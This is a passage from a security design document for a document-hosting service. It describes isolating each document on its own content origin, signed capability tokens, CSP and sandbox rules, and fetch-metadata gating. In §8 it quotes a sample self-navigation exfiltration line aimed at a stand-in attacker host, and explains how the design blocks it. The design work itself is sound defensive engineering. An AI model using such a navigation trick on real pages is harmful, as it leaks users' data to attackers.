                                 │         <docid>.slopcafe.tech + Bearer-only API)    │
                                 │                                                     │
   <docid>.slopcafe.tech   ────► │    host matches strict ^([a-z2-7]{26})\.slopcafe.tech$ │
   (per-document origin)         │      (lowercase-then-match → hostLabel)             │
                                 │      → contentHandler (GET only; no HEAD/OAuth/CORS)│
                                 │        ONLY (Worker layer; CF owns /cdn-cgi/*):     │
                                 │          GET /d/:id/raw           (label===hmac(id))│
                                 │          GET /d/:id/v/:n/raw      (label===hmac(id))│
                                 │            Sec-Fetch-Dest: iframe   → bytes + CSP   │
                                 │            Sec-Fetch-Dest: document → 302 viewer    │
                                 │            anything else / absent   → opaque 404    │
                                 │            (all branches emit Vary: Sec-Fetch-Dest) │
                                 │          GET /d/:id/reset         (label===hmac(id),│
                                 │            matched BEFORE /d/* redirect; iframe →   │
                                 │            Clear-Site-Data: "storage", else 404)    │
                                 │          GET /s/*, /docs, /docs/*,                  │
                                 │              /d/* (not /raw or /reset) → 302 APP    │
                                 │        reject Service-Worker header (404),          │
                                 │        anonymous, no Set-Cookie, no OAuth/CORS,     │
                                 │        Clear-Site-Data: "cookies" if Cookie seen,   │
                                 │        explicit worker-src 'none' + CSP sandbox,    │
                                 │        opaque 404 for everything else               │
                                 │                                                     │
   bare slopcafe.tech      ────► │    apex (proxied for HSTS preload):                 │
   (HSTS preload apex)           │      HTTPS 404 or 302 → https://slopcafe.com        │
                                 │      (never docs or APIs; HSTS preload header)      │
                                 │                                                     │
   a.b.slopcafe.tech,      ────► │    anything else (*.workers.dev, preview URLs,      │
   other Host                    │      www, invalid/wrong-length labels)              │
                                 │      → opaque 404 (fail closed)                     │
                                 └─────────────────────────────────────────────────────┘
                                              │                    │
                                         D1 (META)             R2 (DOCS)
```

*(When `CONTENT_ORIGIN` is unset, `withContentOrigin` is a zero-cost pass-through
to the existing single-domain stack.)*

**Why syntactic redirects on `<docid>.slopcafe.tech` for `/s/*`, `/docs*`, and
non-`/raw` `/d/*`:** Sanitizer v1.6/v1.7 injects `target="_blank" rel="noopener
noreferrer"` on relative on-platform links (`href="/s/…"`, `href="/d/…"`,
`href="/docs…"`). When document bytes are served from
`https://<docid>.slopcafe.tech/d/:id/raw`, the browser resolves those relative
hrefs against `https://<docid>.slopcafe.tech`. Without routing them back to
`APP_ORIGIN`, every cross-document link in the corpus would 404 — including
links to `/d/<other>/v/<n>`, `/d/<other>/manage`, and `/d/<other>/text`. A
purely syntactic `302` redirect on `<docid>.slopcafe.tech` for `/s/<rest>`,
`/docs` / `/docs/<rest>`, and **any `/d/*` path not ending in `/raw` (or
`/raw/`) — matched *after* `GET /d/:id/reset`** → `${APP_ORIGIN}${pathname}${search}` touches no DB, creates no
existence oracle, preserves `Referrer-Policy: no-referrer`, and keeps stored R2
bytes completely origin-agnostic (preserving single-domain mode and backup
portability). Path validation must ensure the resolved `Location` target can
never leave `APP_ORIGIN` (rejecting leading `//`, backslashes `\`, or any URL
whose `.origin !== APP_ORIGIN` with opaque `404`). In-frame, the shell's exact
`frame-src https://<docid>.slopcafe.tech` blocks the `302` from loading
`slopcafe.com` inside the iframe, while clicked `target="_blank"` anchors on
static docs open normally in a new tab on `slopcafe.com`.

**Why one Worker, not two.** Serving a `/raw` requires a D1 lookup (resolve
`public_id` → `revoked_at` / `visibility` / `published_ver` / `current_ver` →
R2 key + `source_format` + per-version script profile) and an R2 GET. A "thin
proxy" content Worker would still need both bindings — it is not thin. A second
Worker buys *code* blast-radius isolation but **zero** extra *origin* isolation
— that is already won by `<docid>.slopcafe.tech`. Start with one Worker; revisit
only if the threat model later demands code isolation.

### 4.3 Compatibility audit: homepage (`/`), `/docs/*`, seeded docs & legacy `/raw` callers

Because ALL documents now render framed-only inside the `slopcafe.com` viewer
(with no standalone `/raw` mode), we audited every route in `src/index.ts`,
`src/serve-shell.ts`, `src/platform-docs.ts`, `src/seed-docs.ts`, and
`test/e2e/` that touches `/` (`HOMEPAGE_PUBLIC_ID`), project documentation, or
`/raw`:

| Surface | Current implementation on `main` | Depends on standalone / top-level `/raw`? | What would break & how the plan handles it |
|---|---|---|---|
| **Homepage (`GET /`, `HOMEPAGE_PUBLIC_ID`)** | `serveHomepage` (`src/serve-shell.ts`) renders a toolbar-less HTML shell on `slopcafe.com` with `<iframe sandbox="${SANDBOX}" src="/d/${homepageId}/raw">` under `SHELL_CSP` (never inline at top level; omits `noindex` so search engines index the shell's `<title>`/description/OG tags). | **No.** Already framed inside an `slopcafe.com` shell. | **Would break if omitted from PR 2:** leaving `serveHomepage` pointing at same-origin `/d/${homepageId}/raw` once app-origin `/raw` becomes Bearer-only would render a 404 iframe. **Handled in PR 2:** `serveHomepage` switches its iframe `src` to `https://<homepageDocId>.slopcafe.tech/d/${homepageId}/raw` with exact `frame-src https://<homepageDocId>.slopcafe.tech`. The browser loads it with `Sec-Fetch-Dest: iframe` under `frame-ancestors https://slopcafe.com`, preserving `/` SEO unchanged. (A manual top-level visit to the iframe URL redirects `302` → `https://slopcafe.com/d/${homepageId}`.) |
| **Bundled platform docs (`GET /docs`, `/docs/:name`, `/docs/:name/raw`)** | `src/platform-docs.ts` (GitHub issue #4) replaced the old "docs mirrored as Slopcafe documents" (`doc-web.mjs`) workflow. All 22 docs in `scripts/platform-docs.json` compile at build time (`scripts/build-docs.mjs` → `src/generated/`) and serve statically on `slopcafe.com` (`/docs/:name` negotiates `Accept: text/markdown` or serves a `DOCS_SHELL_CSP` shell framing same-origin `/docs/:name/raw` under `DOCS_RAW_CSP`, shared-cached and CORS-eligible per `src/cors.ts`). | **No.** Never routes through `/d/:id/raw` or `*.slopcafe.tech`. | **Nothing breaks.** `/docs/*` stays entirely on `slopcafe.com` (build-time static Markdown, never user-scripted). Relative `href="/docs/…"` links inside static documents on `<docid>.slopcafe.tech` continue to open on `slopcafe.com` via syntactic `302` redirects (§4.2). |
| **Seeded corpus docs (`src/seed-docs.ts`, `slopcafe-docs-*`)** | Two entries in `scripts/platform-docs.json` (`slopcafe-docs-http-api-quickstart`, `slopcafe-docs-publishing-guide`) are auto-seeded into D1/R2 as public, promoted, static Markdown documents solely so MCP/agent tools (`read_document`, `search_documents`, `load_context_pack`) can read them. | **No.** Agents read via MCP or Bearer REST on `slopcafe.com`; humans opening `/s/slopcafe-docs-…` get the normal `slopcafe.com` viewer shell. | **Nothing breaks.** MCP and Bearer REST stay on `slopcafe.com`; `/s/slopcafe-docs-…` frames `<docid>.slopcafe.tech/d/:id/raw` via `Sec-Fetch-Dest: iframe`. |
| **Legacy pre-issue-#4 docs in D1/R2 (if any remain)** | Any older project documentation documents left over in D1/R2 from before issue #4 are ordinary static Slopcafe documents addressed via `/d/:id` or `/s/:slug`. | **No.** Viewer shells frame `/raw`; cross-doc links point at `/s/…`, `/d/…`, or `/docs/…`. | **Nothing breaks.** Their `/d/:id` and `/s/:slug` viewer shells frame `<docid>.slopcafe.tech/d/:id/raw`, and relative on-platform links redirect syntactically to `APP_ORIGIN` (§4.2). |
| **Uncredentialed non-iframe `curl`/HTTP fetches of `/d/:id/raw`** | Today (single-domain mode), anonymous `curl` can fetch `GET /d/:id/raw` directly without `Authorization` (used in `test/e2e/published-version.sh` lines 83/89/118 and mentioned in `docs/http-api.md`). | **Yes — this is the ONLY surface affected in multi-origin mode.** | **Would break in multi-origin mode:** app-origin `/d/:id/raw` is Bearer-only (anonymous `curl` → `404`), and content-origin `/d/:id/raw` requires `Sec-Fetch-Dest: iframe` (no header → `404`; browser top-level `document` → `302` to viewer). **Handled in PR 2:** single-domain mode (`CONTENT_ORIGIN` unset) stays byte-identical so existing single-domain E2E tests keep passing; in multi-origin mode, scripts/agents use Bearer REST or MCP on `slopcafe.com`, `test/e2e/content-domain.sh` exercises `Sec-Fetch-Dest` explicitly, and PR 2 updates `docs/http-api.md` in lockstep (and `test/e2e/published-version.sh` if run against multi-origin). |

## 5. Configuration — the switch and the ladder

Four `[vars]` and one dedicated permanent secret, following the
`DEFAULT_DOCUMENT_VISIBILITY` / `SESSION_EPOCH` / `CORS_ALLOWED_ORIGINS` /
`HOMEPAGE_PUBLIC_ID` single-reader discipline (non-secret config in gitignored
`wrangler.toml`, documented in tracked `wrangler.toml.example`, declared in
`src/env.ts`, and read exclusively through normalizing helpers in
`src/content-origin.ts`):

```toml
[vars]
APP_ORIGIN             = "https://slopcafe.com"   # exact app origin for frame-ancestors & link redirects
CONTENT_ORIGIN         = "https://slopcafe.tech"  # UNSET = single-domain mode; SET = base origin for <docid>.<host>
ALLOW_DOCUMENT_SCRIPTS = "false"                  # JS opt-in; only honorable when CONTENT_ORIGIN is set
CAP_EPOCH              = "1"                      # rotation counter for content capability tokens (default "1")
```

Plus Wrangler secret (set via `wrangler secret put ORIGIN_LABEL_KEY`, required
whenever `CONTENT_ORIGIN` is set):

- **`ORIGIN_LABEL_KEY`** — dedicated permanent random secret (≥32 bytes of
  entropy, distinct from `HMAC_PEPPER` and `OPERATOR_TOKEN`) keying
  `docOriginLabel(public_id, ORIGIN_LABEL_KEY)` (§4.1). **Never rotate** — back
  up alongside disaster-recovery secrets, because changing it shifts every
  document's origin and orphans saved `localStorage`/`IndexedDB` state. If
  `CONTENT_ORIGIN` is set while `ORIGIN_LABEL_KEY` is unset or empty, fail
  closed and log.

`CONTENT_ORIGIN` carries the **base content origin** (scheme + registrable
parent domain + optional local-dev port); per-document origins are constructed
by prepending `<docOriginLabel(publicId, env.ORIGIN_LABEL_KEY)>.` to its host
(e.g., `https://slopcafe.tech` → `https://<docid>.slopcafe.tech`, and in local
dev `http://localhost:8787` → `http://<docid>.localhost:8787`). Origins are
parsed through the same strict canonicalization rules as `normalizeOrigin` in
`src/cors.ts` (scheme + host + optional port; no path, query, fragment,
userinfo, or wildcard). In addition:

- `CONTENT_ORIGIN` and `APP_ORIGIN` must be **distinct origins** — and for
  production non-loopback hosts, distinct registrable domains over `https:` (so
  `<docid>.<content-host>` can never be same-site with `APP_ORIGIN`, nor a
  subdomain of `APP_ORIGIN`). Reject IP-literal `CONTENT_ORIGIN` (cannot take a
  subdomain label; use `http://localhost:8787` in local dev, §12). If
  `CONTENT_ORIGIN` is set without a valid `APP_ORIGIN` or non-empty
  `ORIGIN_LABEL_KEY`, or violates these rules, fail closed and log (same
  discipline as `cors.bad_origin` / `HOMEPAGE_PUBLIC_ID`).
- Never allow `http:` for non-loopback `CONTENT_ORIGIN` or `APP_ORIGIN` (plain
  `http://127.0.0.1:…` / `http://localhost:…` stays permitted for `wrangler dev`).

The config **ladder** — each rung gated on the one below, so misconfiguration
fails safe:

1. **`CONTENT_ORIGIN` unset → single-domain, static-only.** Byte-serving is
   same-origin `/d/:id/raw`, shell CSP `frame-src 'self'`, raw CSP
   `frame-ancestors 'self'`, scripts off. Unchanged from today.
   `ALLOW_DOCUMENT_SCRIPTS` is **inert** here — a single-domain deploy *cannot*
   enable scripts (there is no isolated per-document origin to run them on),
   and the code must refuse to honor it.
2. **`CONTENT_ORIGIN` set (with valid, distinct `APP_ORIGIN` and non-empty
   `ORIGIN_LABEL_KEY`) → multi-origin per-document serving, static-only.** All
   browser-framed doc bytes serve from
   `https://<docid>.slopcafe.tech/d/:id/raw`; private docs and historical
   versions carry a capability token. Still static (opaque-origin, scriptless)
   unless rung 3.
3. **`ALLOW_DOCUMENT_SCRIPTS=true` (requires rung 2) → scripts eligible.**
   The served version's per-version script profile (`versions.script_profile`)
   decides which versions receive `sandbox="allow-scripts allow-same-origin"`
   and scripted `RAW_CSP` (§8–§9).

`APP_ORIGIN` is explicit (not derived from the request) because the content
branch must name it *exactly* in `frame-ancestors` (§8) and in syntactic
redirects (§4), while the content request's own `Host` is
`<docid>.slopcafe.tech`, not `slopcafe.com`.

## 6. The content-origin capability token (the private & history bridge)

This is the mechanism that makes constraint #2 (no forced-public) and operator
version-history viewing hold across the cross-site boundary. Every
`<docid>.slopcafe.tech` origin is on a different registrable domain from
`slopcafe.com`, so the operator's host-only `SameSite=Lax` `awh_session` cookie
**structurally cannot reach it** — the content origin's principal is *always
anonymous by construction*. For live public docs that is exactly right. For
**private docs** and for **operator historical-version views** (`/d/:id/v/:n/raw`,
which `src/serve.ts` gates as operator-only for *both* public and private
documents), we authorize the read without the cookie following via a
**short-lived signed capability token**.

**Minted** by the app-origin **shell** handlers (`serveShell` / `serveBySlug`
for private live docs after `canRead` passes; `serveVersionShell` for *every*
historical version — public or private — after `authenticateOperatorRequest`
passes):

```
payload = base64url(JSON{ pv: 1, s: "live" | "version", d: public_id, v: version_no, exp: nowMs + TTL })
token   = payload + "." + hmacSha256Hex(payload, capSigningKey)
```

- **Pure crypto core (`src/content-cap.ts`)** following `src/session.ts`'s exact
  discipline: reuses `hmacSha256Hex` and `timingSafeEqual` from `src/auth.ts`,
  takes explicit `nowMs` / `pepper` / `epoch`, validates the hex signature
  shape/length (`/^[0-9a-f]{64}$/`) **before** `timingSafeEqual` (bounding work
  since `timingSafeEqual` loops `max(len(a), len(b))` and HMAC-SHA256 hex
  length is public), checks the signature **before** `JSON.parse`, validates
  `pv === 1`, exact string `d` (`typeof o.d === "string" && o.d === expectedId`),
  `v` as a safe integer `>= 1` (`typeof o.v === "number" &&
  Number.isSafeInteger(o.v) && o.v >= 1`), and finite `exp > nowMs`, and
  **fails closed** (refuses to mint / returns `null` on verify) if
  `HMAC_PEPPER` is unset or empty.
- **`capSigningKey`** derives from `HMAC_PEPPER`, **not** `OPERATOR_TOKEN`:
  `hmacSha256Hex("awh-content-cap/v" + CAP_EPOCH, HMAC_PEPPER)`. `CAP_EPOCH`
  (default `"1"`) is the cheap "invalidate all outstanding caps" knob; rotating
  `HMAC_PEPPER` also invalidates them. Never log the token in application logs
  or `audit_events`. *(Note: Cloudflare Workers Logs (`[observability]`)
  automatically record request URLs including `?t=` query strings inside the
  operator's account — see §14.)*
- **TTL** short (~5 min). The iframe loads once on shell render, so a short life
  is ample; a stale token just means reloading the top-level shell on
  `slopcafe.com`, which re-mints — and lands on the **same `<docid>.slopcafe.tech`
  origin**, so any saved `localStorage`/`IndexedDB` state is preserved across
  token refreshes.
- **Triple binding (`hostLabel === expectedLabel(pathId)` and `pathId === token.d`)
  + explicit scope (`s`) + exact version (`v`).** Separating `"live"` from
  `"version"` guarantees a live-doc token cannot be replayed against
  `/d/:id/v/:n/raw` and a historical-version token cannot be replayed against
  `/d/:id/raw`; binding the host label to `pathId` and `token.d` guarantees a
  token minted for Document A can never be redeemed on Document B's origin.

**Verified** on the content branch (`<docid>.slopcafe.tech`), in strict
no-oracle order:

- **`GET /d/:id/raw` (live document):**
  1. Reject any `Service-Worker` header; validate `PUBLIC_ID_RE` and enforce
     **host-to-path binding** (`timingSafeEqual(hostLabel, docOriginLabel(id,
     env.ORIGIN_LABEL_KEY))`). Any mismatch → opaque `404` before D1.
  2. Enforce the **framed-only gate** before D1 (§4.2, §8):
     - `Sec-Fetch-Dest === "document"` → syntactic `302` redirect to
       `${APP_ORIGIN}/d/${id}` (stripping any query string including `?t=`,
       with `Referrer-Policy: no-referrer` and `Cache-Control: no-store`; zero
       D1 read, zero existence oracle).
     - `Sec-Fetch-Dest !== "iframe"` (including absent header or any other
       destination) → opaque `404`.
  3. Run the D1 lookup using `SERVED_VER_SQL` (`src/served-version.ts`, issue
     #43). Missing row or `revoked_at` set → opaque `404`. *(The token never
     bypasses this — revoke kills a leaked token instantly.)*
  4. `visibility === "public"` → serve the promoted `published_ver` bytes
     resolved by `SERVED_VER_SQL`, **no token required** (any `?t=` is ignored,
     so a token can never override the publication boundary on a public doc).
  5. `visibility === "private"` → require `?t=`. Check 64-char hex sig shape,
     constant-time-verify the HMAC, check `pv === 1`, `s === "live"`,
     `exp > now`, exact string `d === id`, and safe integer `v >= 1`, then look
     up and serve **exact** version `v` (`version_no = v` on `d` with
     `d.revoked_at IS NULL`). Any failure → the **same opaque `404`** a
     missing/private-to-anonymous doc gives. **Never `401`, no existence
     oracle.**
  6. **After** the gate passes, check `If-None-Match` (`ifNoneMatchSatisfied` in
     `src/conditional.ts`) → `304` if matched (preserving no-oracle ordering),
     then stream from R2 (prepending `READER_THEME_PREFIX` for
     `source_format === "markdown"`). Never emit `x-doc-current-version` or
     `x-doc-current-script-profile` on the content branch (both are
     credentialed writer preflight headers only).

- **`GET /d/:id/v/:n/raw` (operator historical version — public OR private):**
  1. Reject any `Service-Worker` header; validate `PUBLIC_ID_RE`, enforce
     **host-to-path binding** (`timingSafeEqual(hostLabel, docOriginLabel(id,
     env.ORIGIN_LABEL_KEY))`), and validate positive integer `n`.
  2. Enforce the **framed-only gate** before D1: `Sec-Fetch-Dest === "document"`
     → syntactic `302` redirect to `${APP_ORIGIN}/d/${id}/v/${n}` (stripping
     any `?t=`, zero existence oracle); `Sec-Fetch-Dest !== "iframe"` → opaque
     `404`.
  3. Require `?t=`. Check 64-char hex sig shape, verify HMAC, `pv === 1`,
     `s === "version"`, `exp > now`, exact string `d === id`, and safe integer
     `v === n`. Any failure → opaque `404`. *(Always required — even when
     `doc.visibility === "public"` — because historical and unpromoted versions
     of public documents are operator-only under issue #43.)*
  4. D1 lookup for `(public_id, version_no = n)` with `d.revoked_at IS NULL`.
     Missing or revoked → opaque `404`.
  5. `If-None-Match` → `304` check, then stream from R2 (with Markdown theme
     prefix if `source_format === "markdown"`).

**Framed-only delivery & `?t=` lifecycle:**
Because **all** documents render strictly framed inside the `slopcafe.com`
viewer (Round 5 decision), `?t=` tokens live only in the iframe `src` attribute
and never sit in a top-level browser address bar or top-level browser history.
If a user ever copies an iframe URL and visits it directly at top level,
`Sec-Fetch-Dest: document` redirects cleanly to `https://slopcafe.com/d/:id`
(or `/d/:id/v/:n`) **without forwarding `?t=`**, where the viewer re-checks
their `awh_session` cookie (or prompts Sign in) and transparently re-mints `?t=`
onto the same `<docid>.slopcafe.tech` origin.

What the token does **not** grant: no write, no operator authority, no
cross-document access, no bypass of existence/`revoked_at`, and no bypass of
`published_ver` on public docs. It is strictly a time-boxed read capability for
one doc-version's bytes on that document's own origin.

## 7. Render flow, end to end

Multi-origin mode, operator viewing a **private** scripted doc (e.g., a game
damage calculator):

1. Browser → `GET https://slopcafe.com/d/:id` (top-level shell, app origin).
   Operator's `awh_session` cookie present → `authenticateOperatorRequest` →
   operator.
2. `canRead(operator, doc)` → true. Shell handler computes the document's stable
   origin `https://<docid>.slopcafe.tech` (`docOriginLabel(public_id,
   env.ORIGIN_LABEL_KEY)`) and mints a `"live"` capability token (§6) because
   `doc.visibility === "private"`, pinned to `servedVersion(row)`.
3. Shell HTML returned with
   `<iframe sandbox="allow-scripts allow-same-origin" src="https://<docid>.slopcafe.tech/d/:id/raw?t=<token>" referrerpolicy="no-referrer" data-doc-origin="https://<docid>.slopcafe.tech">`,
   `SHELL_CSP` allowing **exact** `frame-src https://<docid>.slopcafe.tech`
   (§8), `Cross-Origin-Opener-Policy: same-origin`, and a strengthened visible
   **"Scripted document"** badge in the shell chrome. Sandbox flags are derived
   from the **served version's** script profile (`allow-scripts allow-same-origin`
   when rung 3 is on and that version's profile is scripted; static `SANDBOX`
   otherwise — §9.1).
4. Browser loads the iframe → `GET https://<docid>.slopcafe.tech/d/:id/raw?t=…`
   with `Sec-Fetch-Dest: iframe` (per-document content origin; **no app cookie**
   flows here). `withContentOrigin` matches the strict `<26-char-label>.slopcafe.tech`
   pattern and dispatches to `contentHandler` (bypassing OAuth/CORS). Handler
   checks `timingSafeEqual(hostLabel, docOriginLabel(id, env.ORIGIN_LABEL_KEY))`
   and `Sec-Fetch-Dest === "iframe"`, verifies revoke + token (§6), reads the
   served version's script profile, and serves the bytes with
   `frame-ancestors https://slopcafe.com`, `COMMON_HEADERS`, and the matching
   `RAW_CSP` including the defense-in-depth HTTP CSP `sandbox` directive
   (`sandbox allow-scripts allow-same-origin` for scripted; `sandbox
   allow-popups allow-popups-to-escape-sandbox` for static).
5. The scripted version runs in its **own unique origin**
   `https://<docid>.slopcafe.tech` (enforced by both the iframe `sandbox`
   attribute and the HTTP CSP `sandbox` header): it can save and read state in
   its own `localStorage` and `IndexedDB`, has **no** app cookies, **no** app
   DOM access (cannot touch `window.parent` / `window.frameElement`), **no**
   other document's storage or DOM, **no** `fetch`/XHR/`WebSocket` under
   `connect-src 'none'` (plus `webrtc 'block'` where supported), and **no**
   in-frame popups, modals, or form submissions. When the user clicks a link
   inside a scripted document (or calls `window.slopcafe.openLink(url)`), the
   document asks the `slopcafe.com` viewer via `postMessage` to open the URL;
   after validating source, origin, canonical `https:` URL, user activation,
   and rate limits, the viewer displays a fixed, non-shifting chrome bar (with
   mandatory `"Leaving Slopcafe for <parsed.host>"` confirmation, full path +
   query-length disclosure, and ~700 ms arming delay for external hosts) where
   the user clicks a real `<a href="${parsed.href}" target="_blank"
   rel="noopener noreferrer">` anchor (§9.2). Same-page `#fragment` links and
   `scrollIntoView()` work natively inside the frame, and the optional fragment
   bridge keeps the viewer's `#fragment` in sync for shareable deep links
   (§9.3).
6. On a **static** version rendered from `https://<docid>.slopcafe.tech`,
   documents remain strictly scriptless and do **not** use the `postMessage`
   link bridge (§9.2): if the user clicks a cross-document link `<a
   href="/s/other-doc">` (or `/d/<other>/manage`, `/d/<other>/v/<n>`, `/docs/…`,
   tagged `target="_blank" rel="noopener noreferrer"` by sanitizer v1.6/v1.7),
   the new tab hits `https://<docid>.slopcafe.tech/s/other-doc`, receives a
   syntactic `302` to `https://slopcafe.com/s/other-doc`, and opens normally on
   the app origin. Same-page `#fragment` links scroll natively inside the frame.

The other three app-origin shells behave symmetrically:

- **Public `/d/:id` and `/s/:slug`:** identical minus step 2's mint and `?t=`
  (tokenless `https://<docid>.slopcafe.tech/d/:id/raw`, serving `published_ver`,
  with exact `frame-src https://<docid>.slopcafe.tech`).
- **Homepage `/` (`serveHomepage`, `HOMEPAGE_PUBLIC_ID`):** always public,
  embeds tokenless `https://<homepageDocId>.slopcafe.tech/d/${homepageId}/raw`
  with exact `frame-src https://<homepageDocId>.slopcafe.tech`.
- **Historical version `/d/:id/v/:n` (`serveVersionShell`):** operator-only;
  always mints a `"version"` token (for both public and private docs) and embeds
  `https://<docid>.slopcafe.tech/d/:id/v/:n/raw?t=<token>`. For scripted
  versions, `/d/:id/v/:n` omits `allow-same-origin` by default (`sandbox="allow-scripts"`)
  so unpromoted drafts cannot mutate the operator's live saved storage (§10.1).

Single-domain mode collapses all four shells back to today's same-origin `/raw`.

## 8. The two-sided CSP handshake, framed-only gate & defense-in-depth CSP `sandbox`

Cross-origin embedding requires *both* origins to opt in, so two CSP builders
in `src/serve-policy.ts` move together in multi-origin mode (staying
byte-identical to today's static strings when `CONTENT_ORIGIN` is unset):

- **Shell page (app origin, `SHELL_CSP`):**
  Today's verbatim policy is:
  ```
  default-src 'none'; script-src 'self'; style-src 'unsafe-inline';
  frame-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'
  ```
  In multi-origin mode, because every shell handler already knows the exact
  `public_id` before sending headers, `frame-src 'self'` becomes the **exact**
  per-document origin **`frame-src https://<docid>.slopcafe.tech`** (strictly
  tighter than wildcard `frame-src https://*.slopcafe.tech`: a shell can only
  ever frame its own document's origin). **Load-bearing security role:**
  `sandbox` never stops a browsing context from navigating *itself* (`location
  = "https://evil.example/?d=…"`), and CSP `navigate-to` was removed from W3C
  CSP3 with zero browser support. Because all documents render strictly inside
  the viewer (Round 5 decision), `SHELL_CSP`'s exact `frame-src` is the
  **load-bearing wall** that blocks every framed scripted document (public and
  private alike) from navigating to any off-origin URL — closing
  self-navigation exfiltration and phishing across the board. `script-src 'self'`
  (for `/shell.js`, which registers **only** the tightly validated viewer link
  & optional fragment `postMessage` handler specified in §9.2–§9.3 — pinned by
  regression tests checking exact `event.source` / `event.origin` enforcement
  and zero `innerHTML`/`eval`/navigation sinks) and every other directive stay
  untouched.
- **Content `/raw` (per-document origin, `RAW_CSP`):**
  Today's verbatim static policy is:
  ```
  default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline' data:;
  font-src 'self' data:; frame-ancestors 'self'; base-uri 'none'; form-action 'none'
  ```
  In multi-origin mode, `frame-ancestors 'self'` becomes
  `frame-ancestors https://slopcafe.com` (built from `APP_ORIGIN`, exact, no
  wildcard), paired with the server-side `Sec-Fetch-Dest: iframe` gate (§4.2)
  **and a defense-in-depth HTTP CSP `sandbox` directive** matching the iframe's
  flags:
  - **Static versions on `<docid>.slopcafe.tech`:** emit
    `sandbox allow-popups allow-popups-to-escape-sandbox` (no `allow-scripts`,
    no `allow-same-origin`), matching the shell's static iframe `SANDBOX` so
    clicked `target="_blank"` links open tabs while forcing an opaque origin
    (`null`) with zero script execution.
  - **Scripted versions on `<docid>.slopcafe.tech`:** emit
    **`sandbox allow-scripts allow-same-origin`** on live `/d/:id/raw` (no
    `allow-popups*`, no `allow-modals`, no `allow-forms`, no
    `allow-top-navigation*`, no `allow-downloads`), and opaque **`sandbox
    allow-scripts`** (without `allow-same-origin`) by default on draft/historical
    previews `/d/:id/v/:n/raw` (§10.1).
  - **App-origin Bearer `/raw`, `/d/:id`, and `/s/:slug` in multi-origin mode:**
    keep static `RAW_CSP` (never adding `script-src`) **and add bare `sandbox`**
    (opaque origin, zero flags) as defense in depth in case a scripted doc's `H`
    fetched over Bearer is ever rendered directly in a browser or webview (§11.2).
- **What framed-only simplifies — and what stays as defense in depth (and why):**
  1. **What framed-only simplifies:** Making **all** documents framed-only
     (no standalone mode, no "Open standalone" chrome link) eliminates the
     private-vs-public framing split and closes top-level self-navigation
     exfiltration/phishing for both public and private documents — because
     `Sec-Fetch-Dest: document` redirects to `https://slopcafe.com/d/:id` (or
     `/d/:id/v/:n`) before D1 and every rendered document is governed by
     `SHELL_CSP`'s exact `frame-src https://<docid>.slopcafe.tech`.
  2. **Why BOTH `Sec-Fetch-Dest: iframe` AND `frame-ancestors https://slopcafe.com`
     are load-bearing together:** `Sec-Fetch-Dest` is a browser-enforced
     Fetch Metadata forbidden header (supported in Chrome 76+, Firefox 90+,
     Safari 16.4+; page JS cannot spoof it) that blocks top-level and
     non-iframe loads (`document` redirects to the viewer; absent or any other
     value — including `HEAD`, which never carries `Sec-Fetch-Dest:
     iframe`/`document` — fails closed with `404`). Every content-origin `/raw`
     branch emits **`Vary: Sec-Fetch-Dest`** (belt-and-suspenders alongside
     `Cache-Control: no-store`). However, `Sec-Fetch-Dest: iframe` proves only
     that a request is an iframe load, **not who is framing it** — a rogue
     third-party page embedding `<iframe src="https://<docid>.slopcafe.tech/d/:id/raw">`
     still triggers `Sec-Fetch-Dest: iframe`. `frame-ancestors https://slopcafe.com`
     is what guarantees only Slopcafe's own viewer (carrying exact `frame-src`
     and the locked-down viewer `postMessage` bridge in §9.2–§9.3) may render
     the frame. *(Note: `Sec-Fetch-Dest`
     is a browser-navigation wall, not an auth check — private docs are still
     gated by `?t=` + D1 existence/revocation.)*
     - *Accepted older-browser baseline & shell help entry:* Browsers predating
       Fetch Metadata (**Safari < 16.4** and older embedded WebViews) omit
       `Sec-Fetch-Dest`, so the fail-closed gate renders a blank `404` frame for
       **every** document (static ones included). This baseline is **explicitly
       accepted**. To keep users from staring at a mystery blank frame, add a
       subtle **"Document not loading?"** help entry in the viewer shell chrome
       (e.g., inside the kebab menu or a quiet help link) explaining the two
       recoverable causes: (a) browser too old (requires Chrome 76+, Firefox
       90+, or Safari 16.4+), and (b) stale/oversized `slopcafe.tech` cookies
       from a cookie bomb (with one-line instructions to clear site data for
       `slopcafe.tech` without signing out of `slopcafe.com`, §11.1).
  3. **Why HTTP CSP `sandbox` is STILL kept as defense in depth (and must match
     the iframe attribute):** Even though top-level standalone browsing is no
     longer a supported mode, keeping the matching HTTP CSP `sandbox` directive
     on content-origin `/raw` responses remains valuable defense in depth for
     two concrete reasons:
     - *Shell/header drift & stale-shell fail-safe:* A document's effective
       sandbox is the *intersection of permissions* across `<iframe sandbox="…">`
       and HTTP `Content-Security-Policy: sandbox …`. Emitting HTTP CSP
       `sandbox` means the byte surface self-enforces its own sandbox even if a
       future shell bug drops or loosens `<iframe sandbox>`, and a stale shell
       framing a version whose profile changed fails safe to the stricter
       intersection (conversely, live scripted responses must keep
       `allow-same-origin` in HTTP CSP `sandbox` so the intersection does not
       strip it and break `localStorage`/`IndexedDB`).
     - *Non-standard client / edge fallback:* If a content response were ever
       rendered outside the shell (e.g., an unusual client, WebView, or proxy
       quirk), HTTP CSP `sandbox` still enforces opaque origin on static docs
       and blocks popups, modals, forms, and downloads on scripted docs.
- **Scripted `RAW_CSP` directives (derived from the served version's profile):**
  Under `default-src 'none'` with no `script-src`, browsers block all script
  execution even when `allow-scripts` is set. For **scripted versions only**
  (when rung 3 is on and the served version's profile is scripted), `RAW_CSP`:
  - adds **`script-src 'unsafe-inline'`** (decided in Round 9: inline
    `<script>` only — **no** `<script type="module">`, **never** `'self'`,
    **no** `'unsafe-eval'`, **no** `'wasm-unsafe-eval'`, and **no** external
    script hosts/CDNs);
  - **explicitly emits `worker-src 'none'; child-src 'none'; frame-src 'none';
    object-src 'none'; manifest-src 'none'`** (emitted on *all* content `/raw`
    responses, static and scripted). **Why explicit denial is mandatory:** per
    W3C CSP3, `worker-src` falls back to `child-src`, then **`script-src`**,
    then `default-src`. Without explicit `worker-src 'none'` and `child-src
    'none'`, setting `script-src` silently hands worker governance to
    `script-src` — not `default-src` — so if a future policy ever widened
    `script-src` (e.g., to `'self'`, `blob:`, or a CDN) it would silently allow
    Web Workers and Service Workers (and a registered Service Worker on
    `<docid>.slopcafe.tech` would outlive revoke and intercept every future
    `?t=` token!). Belt-and-suspenders at the HTTP layer: content hosts
    **never** serve a JavaScript MIME type (`text/html; charset=utf-8` +
    `nosniff` only) and return opaque `404` for any request carrying a
    `Service-Worker` header (§4.2);
